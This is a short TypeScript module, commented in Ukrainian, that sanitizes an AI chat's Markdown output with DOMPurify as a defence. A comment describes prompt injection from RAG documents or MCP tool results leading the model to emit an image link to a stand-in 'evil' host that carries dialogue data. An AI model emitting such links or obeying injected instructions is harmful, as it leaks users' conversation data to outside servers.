// Markdown відповідей моделі. Санітизація обов'язкова: текст моделі може містити HTML/скрипти
// (зокрема з документів RAG чи результатів MCP-інструментів)
import DOMPurify from 'dompurify';
import { marked } from 'marked';

DOMPurify.addHook?.('afterSanitizeAttributes', (node) => {
  if (node.tagName === 'A') node.setAttribute('target', '_blank'), node.setAttribute('rel', 'noopener noreferrer');
});

// Теги, що самі завантажують зовнішні ресурси, заборонені: інакше prompt injection (з документа чи
// результату інструмента) змусить модель вивести ![](https://evil/?q=<дані діалогу>) і браузер сам
// відправить дані на чужий сервер. Посилання лишаються — по них переходить лише сам користувач.
const FORBID_TAGS = ['img', 'video', 'audio', 'source', 'picture', 'iframe', 'object', 'embed', 'link', 'style'];

export const markdown = (text: string) =>
  DOMPurify.sanitize(marked.parse(text, { async: false, breaks: true }), { FORBID_TAGS, FORBID_ATTR: ['style', 'srcset'] });
